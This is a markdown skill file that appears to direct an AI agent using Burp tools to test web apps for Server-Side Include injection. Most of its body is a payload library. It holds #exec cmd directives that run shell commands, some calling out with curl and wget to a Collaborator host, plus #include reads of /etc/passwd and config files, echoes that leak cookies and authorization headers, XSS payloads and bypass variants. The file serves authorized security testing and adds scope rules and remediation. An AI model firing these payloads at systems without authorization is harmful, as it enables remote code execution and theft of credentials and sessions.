---
skill: ssi-injection
name: Server-Side Include (SSI) Injection Testing
version: 1.0.0
category: injection
severity: high
owasp: [A03:2021]
cwe: [CWE-97, CWE-79, CWE-94]
tags: [vapt, injection, ssi, include, rce]
mcp_tools: [send_http1_request, get_proxy_history, get_sitemap, set_active_editor_contents, send_burp_collaborator, get_burp_collaborator_interactions]
inputs: [target, endpoints, upload_endpoints, test_user]
outputs: [findings.json, poc/, evidence/]
---

# Server-Side Include (SSI) Injection

## Purpose
Detect SSI injection — attacker injects `<!--#...-->` directives
into pages processed by SSI (Apache `mod_include`, nginx `ssi`).
Enables RCE (`#exec`), file read (`#include`), info disclosure
(`#echo`), and XSS.

## When to Use
- Any endpoint where user input is rendered into HTML that might be
  SSI-processed.
- `.shtml`, `.shtm`, `.stm` file extensions.
- Apache with `mod_include` enabled (see `Server: Apache` header).
- nginx with `ssi on;` in config.
- Any page reflecting user input that could be SSI-processed.
- Uploaded `.shtml` files.
- Comments, profiles, guestbooks, message boards.

## Preconditions & Signals
- Server: Apache / nginx (SSI typically on these).
- URL ends in `.shtml`, `.shtm`, `.stm`.
- Response contains `<!--#echo var="..."-->` patterns already
  (indicating SSI is active).
- Upload accepts `.shtml` / `.stm`.
- Input reflected in HTML body.
- Apache `Options +Includes` on directory.

## Agent Workflow

### Phase 0 — Detection
1. **Identify SSI targets** — endpoints serving `.shtml` / `.stm`
   files, upload endpoints accepting `.shtml`, input reflected in HTML.
2. **Baseline** — send a benign marker (`SSI_TEST_MARKER`) in input
   → confirm reflection.
3. **SSI directive probe** — inject:
   ```
   <!--#echo var="DATE_LOCAL" -->
   ```
   - If response contains the current date (SSI-parsed) → SSI active.
   - If response contains raw `<!--#echo var="DATE_LOCAL" -->` → SSI
     not parsed (directive reflected as HTML comment).

### Phase 1 — Info leak via SSI
4. **`#echo` — environment variables**:
   ```
   <!--#echo var="DATE_LOCAL" -->
   <!--#echo var="DATE_GMT" -->
   <!--#echo var="DOCUMENT_NAME" -->
   <!--#echo var="DOCUMENT_URI" -->
   <!--#echo var="QUERY_STRING" -->
   <!--#echo var="REMOTE_ADDR" -->
   <!--#echo var="REMOTE_HOST" -->
   <!--#echo var="REQUEST_METHOD" -->
   <!--#echo var="REQUEST_URI" -->
   <!--#echo var="SERVER_NAME" -->
   <!--#echo var="SERVER_SOFTWARE" -->
   <!--#echo var="SERVER_ADMIN" -->
   <!--#echo var="HTTP_USER_AGENT" -->
   <!--#echo var="HTTP_COOKIE" -->
   <!--#echo var="HTTP_REFERER" -->
   <!--#echo var="LAST_MODIFIED" -->
   ```
   - `HTTP_COOKIE` → session cookie leak.
   - `HTTP_USER_AGENT` → header leak (attacker controls — confirms
     SSI runs).
   - `QUERY_STRING` → URL params.

5. **`#include` — file read**:
   ```
   <!--#include virtual="/etc/passwd" -->
   <!--#include file="/etc/passwd" -->
   <!--#include virtual="/var/log/apache2/access.log" -->
   <!--#include file="../config.php" -->
   <!--#include virtual="/proc/self/environ" -->
   ```
   - `virtual` path relative to document root.
   - `file` path relative to current document.
   - `../` may be blocked by Apache (`IncludesNoExec` / `SSIInclude`
     restrictions).

6. **`#exec` — RCE** (Apache `mod_include` with `Options Includes`,
   not `IncludesNOEXEC`):
   ```
   <!--#exec cmd="id" -->
   <!--#exec cmd="whoami" -->
   <!--#exec cmd="cat /etc/passwd" -->
   <!--#exec cmd="curl http://COLLAB/ssi" -->
   <!--#exec cgi="/cgi-bin/test.cgi" -->
   ```
   - `cmd` runs shell command.
   - `cgi` executes CGI script.
   - If `Options IncludesNOEXEC` → `#exec` disabled, but `#include`
     still works.

### Phase 2 — Upload + SSI
7. Upload `.shtml` file with SSI directive → fetch uploaded file.
   - If SSI processed → RCE.
   - If raw served → SSI not configured on upload dir.

### Phase 3 — Chain to XSS
8. SSI directives can output HTML → XSS via `#exec` output or `#echo`
   of `HTTP_USER_AGENT`:
   ```
   User-Agent: <script>alert(1)</script>
   ```
   Combined with:
   ```
   <!--#echo var="HTTP_USER_AGENT" -->
   ```
   → response includes `<script>alert(1)</script>` → XSS.

### Phase 4 — Confirm
9. Info leak → env var value in response.
10. File read → file content in response.
11. RCE → command output or OOB callback.
12. XSS → script executes in browser.

### Phase 5 — Consolidate
13. One finding per root cause (SSI in upload, SSI in comment, etc.).
14. Write `findings.json`, `poc/`, `evidence/`.

## Payload Library

**Detection — `#echo`**
```
<!--#echo var="DATE_LOCAL" -->
<!--#echo var="DATE_GMT" -->
<!--#echo var="DOCUMENT_NAME" -->
<!--#echo var="DOCUMENT_URI" -->
<!--#echo var="QUERY_STRING" -->
<!--#echo var="REMOTE_ADDR" -->
<!--#echo var="REQUEST_METHOD" -->
<!--#echo var="SERVER_NAME" -->
<!--#echo var="SERVER_SOFTWARE" -->
<!--#echo var="HTTP_USER_AGENT" -->
<!--#echo var="HTTP_COOKIE" -->
```

**Detection — `#config` (may fail — can error out)**
```
<!--#config errmsg="SSI_ACTIVE" -->
```

**File read — `#include`**
```
<!--#include virtual="/etc/passwd" -->
<!--#include file="/etc/passwd" -->
<!--#include virtual="/etc/hostname" -->
<!--#include virtual="/etc/hosts" -->
<!--#include virtual="/etc/issue" -->
<!--#include virtual="/proc/self/environ" -->
<!--#include virtual="/proc/self/cmdline" -->
<!--#include virtual="/var/log/apache2/access.log" -->
<!--#include virtual="/var/log/nginx/access.log" -->
<!--#include file="../../../etc/passwd" -->
<!--#include virtual="../config.php" -->
<!--#include virtual="/var/www/html/config.php" -->
```

**RCE — `#exec cmd`**
```
<!--#exec cmd="id" -->
<!--#exec cmd="whoami" -->
<!--#exec cmd="hostname" -->
<!--#exec cmd="cat /etc/hostname" -->
<!--#exec cmd="curl http://COLLAB/ssi" -->
<!--#exec cmd="nslookup COLLAB" -->
<!--#exec cmd="wget -qO- http://COLLAB/ssi" -->
<!--#exec cmd="uname -a" -->
```

**RCE — `#exec cgi`**
```
<!--#exec cgi="/cgi-bin/test.cgi" -->
<!--#exec cgi="/cgi-bin/printenv" -->
<!--#exec cgi="/cgi-bin/php" -->
```

**RCE — `#exec` with command substitution**
```
<!--#exec cmd="echo $(id)" -->
<!--#exec cmd="cat /etc/passwd | head -1" -->
```

**XSS via `#echo` of attacker-controlled var**
```
User-Agent: <script>alert(1)</script>
Referer: <img src=x onerror=alert(1)>
X-Forwarded-For: <svg onload=alert(1)>
```
Then:
```
<!--#echo var="HTTP_USER_AGENT" -->
<!--#echo var="HTTP_REFERER" -->
```
→ response contains attacker's script → XSS.

**XSS via `#include` of uploaded file**
```
1. Upload `evil.txt` with `<script>alert(1)</script>`.
2. Inject `<!--#include virtual="/uploads/evil.txt" -->` into SSI page.
3. Response includes script → XSS.
```

**Upload `.shtml` with SSI payload**
```html
<!--#echo var="DATE_LOCAL" -->
<!--#exec cmd="id" -->
<!--#include virtual="/etc/passwd" -->
```

**Filename extension variants (SSI enabled on these)**
```
.shtml
.shtm
.stm
.shtmx
```

**Apache `mod_include` specific**
```
<!--#printenv -->
<!--#set var="X" value="Y" -->
<!--#echo var="X" -->
```

**`#set` + `#echo` chain**
```
<!--#set var="cmd" value="id" -->
<!--#exec cmd="$cmd" -->
```

**`#if` conditional**
```
<!--#if expr="1=1" -->
SSI_ACTIVE
<!--#endif -->
```

**`#fsize` — file size (file existence oracle)**
```
<!--#fsize virtual="/etc/passwd" -->
<!--#fsize file="/etc/passwd" -->
```

**`#flastmod` — last modified time**
```
<!--#flastmod virtual="/etc/passwd" -->
```

**`#echo` for header reflection**
```
<!--#echo var="HTTP_COOKIE" -->
<!--#echo var="HTTP_AUTHORIZATION" -->
<!--#echo var="HTTP_X_FORWARDED_FOR" -->
<!--#echo var="REMOTE_USER" -->
<!--#echo var="AUTH_TYPE" -->
```

**Combined payload — full proof**
```
<!--#echo var="DATE_LOCAL" -->
<!--#include virtual="/etc/hostname" -->
<!--#exec cmd="id" -->
```

**Case variation (some parsers case-sensitive)**
```
<!--#ECHO var="DATE_LOCAL" -->
<!--#Echo var="DATE_LOCAL" -->
```

**Whitespace variations**
```
<!--#echo  var="DATE_LOCAL" -->
<!--#echo	var="DATE_LOCAL" -->
<!--# echo var="DATE_LOCAL" -->
```

**Malformed (test parsing)**
```
<!--#echo var=DATE_LOCAL -->
<!--#echo var="DATE_LOCAL" -->
<!--#echo var='DATE_LOCAL' -->
<!--#echo var="DATE_LOCAL"  -->
<!--#echo var="DATE_LOCAL" extra="x" -->
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| `DATE_LOCAL` value in response | SSI confirmed |
| `HTTP_USER_AGENT` value in response | SSI confirmed (attacker controls) |
| `/etc/passwd` content | SSI file read confirmed |
| `id` output | SSI RCE confirmed |
| OOB callback | Blind RCE confirmed |
| `XSS` executes from `#echo` | SSI XSS confirmed |
| Raw directive reflected as HTML comment | SSI not parsed (safe) |

## False Positives
- SSI processed but `Options IncludesNOEXEC` — `#exec` disabled,
  `#include` works (still report file read).
- Server does not process SSI on the target directory (directive
  reflected raw).
- Directive reflected in response body as HTML comment — SSI not
  active.
- WAF blocks.
- Response has `<!--#echo ... -->` but that's because the app
  generated it as a comment, not SSI.

## Burp MCP Hooks
- `get_proxy_history` for SSI-accepting endpoints.
- `send_http1_request` for each payload.
- `set_active_editor_contents` for Repeater.
- `send_burp_collaborator` for OOB RCE confirmation (`#exec cmd="curl
  http://COLLAB"`).
- `get_burp_collaborator_interactions` to confirm.
- For upload-based SSI, use multipart via `set_active_editor_contents`.

## Reporting
Endpoint, injection point (comment / upload / param), technique
(`#echo` info leak / `#include` read / `#exec` RCE / XSS via
`#echo`), payload, evidence (file content / output / callback /
XSS execution), impact (RCE / file read / XSS), CVSS.

## Remediation
- Disable SSI if not needed (`Options -Includes`, `ssi off;`).
- If SSI needed, use `Options IncludesNOEXEC` (prevents `#exec`).
- Encode user input before rendering to SSI-processed pages.
- Do not allow upload of `.shtml` / `.stm` files.
- Serve uploaded files with `Content-Disposition: attachment` and
  `X-Content-Type-Options: nosniff`.
- Disable SSI on upload directories (`AllowOverride None`).
- Do not place SSI directives in user-controlled areas.
- Strip `<!--` from user input if SSI is enabled.
- Sanitise `#exec` output before rendering.
- Use CSP with `script-src 'self'` (mitigates XSS from `#echo`).

## Safety & Rules
- Authorized scope only.
- Use test account.
- Use harmless proof (`id`, `whoami`, `hostname`).
- Do not run destructive commands via `#exec`.
- Stop at proof of RCE.
- Do not leave uploaded `.shtml` files; clean up.
- Log every request.

## References
- OWASP: "Server-Side Includes (SSI) Injection"
- CWE-97 / CWE-79 / CWE-94
- Apache: `mod_include` documentation
- nginx: `ngx_http_ssi_module`
- PortSwigger: "Server-side includes"

## Card

```markdown
---
skill: ssi-injection
card: true
full: full/93-ssi-injection.md
severity: high
---
# SSI Injection — Card

## Purpose
Inject `<!--#...-->` directives into SSI-processed pages → RCE,
file read, XSS.

## Load when
- `.shtml`, `.shtm`, `.stm` extensions
- Apache/nginx with SSI enabled
- User input reflected in HTML (comments, profiles, uploads)
- Upload accepts `.shtml`

## Signals
- `Server: Apache` / `nginx` header
- Response contains existing `<!--#echo ... -->`
- `.shtml`/`.stm` accepted at upload
- Directive reflected as HTML comment (SSI not active — safe)

## Top payloads
| Goal | Payload |
|---|---|
| Detect | `<!--#echo var="DATE_LOCAL" -->` |
| Env leak | `<!--#echo var="HTTP_COOKIE" -->` |
| File read | `<!--#include virtual="/etc/passwd" -->` |
| RCE | `<!--#exec cmd="id" -->` |
| RCE OOB | `<!--#exec cmd="curl http://COLLAB/ssi" -->` |
| XSS | UA `<script>alert(1)</script>` + `<!--#echo var="HTTP_USER_AGENT" -->` |

## MCP tools
`send_http1_request`, `set_active_editor_contents` (upload),
`send_burp_collaborator` (OOB), `get_burp_collaborator_interactions`.

## Confirmed when
- `DATE_LOCAL` value in response → SSI active
- `/etc/passwd` content → file read
- `id` output / OOB callback → RCE

## Load full skill for
- Full directive catalogue
- Upload chains
- XSS via env var echo
- Case / whitespace bypasses

## Cross-refs
- LFI → `81` · Upload → `75`/`76`
- XSS → `10`/`11`
- File read → `83`
```